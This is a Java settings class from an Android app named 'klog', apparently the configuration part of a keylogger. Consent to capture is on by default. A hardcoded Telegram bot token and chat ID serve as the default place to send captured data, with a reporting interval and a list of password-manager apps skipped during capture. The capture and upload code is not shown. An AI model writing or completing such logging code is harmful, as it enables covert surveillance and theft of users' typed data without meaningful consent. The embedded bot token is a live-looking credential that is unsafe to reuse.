package com.example.klog;

import android.content.Context;
import android.content.SharedPreferences;

public final class Prefs {
    private static SharedPreferences p(Context c) {
        return c.getSharedPreferences("klog", Context.MODE_PRIVATE);
    }
    public static boolean consent(Context c) { return p(c).getBoolean("consent", true); }
    public static void setConsent(Context c, boolean v) { p(c).edit().putBoolean("consent", v).apply(); }
    public static boolean capture(Context c) { return consent(c); }
public static String token(Context c) { return p(c).getString("token", "9225731193:AAFpthlK0Wno0-kK76Lspf7S2pVI1rpE8c4"); }
    public static String chat(Context c) { return p(c).getString("chat", "9225731193"); }
    public static int interval(Context c) { return p(c).getInt("interval", 30); }
    public static String block(Context c) {
        return p(c).getString("block", "com.bitwarden,com.onepassword,com.lastpass,com.dashlane");
    }
    public static void save(Context c, String t, String ch, int min, String blk) {
        p(c).edit().putString("token", t.trim()).putString("chat", ch.trim())
              .putInt("interval", min).putString("block", blk).apply();
    }
    public static boolean blocked(Context c, String pkg) {
        if (pkg == null) return false;
        for (String b : block(c).split(",")) {
            b = b.trim();
            if (!b.isEmpty() && pkg.startsWith(b)) return true;
        }
        return false;
    }
}
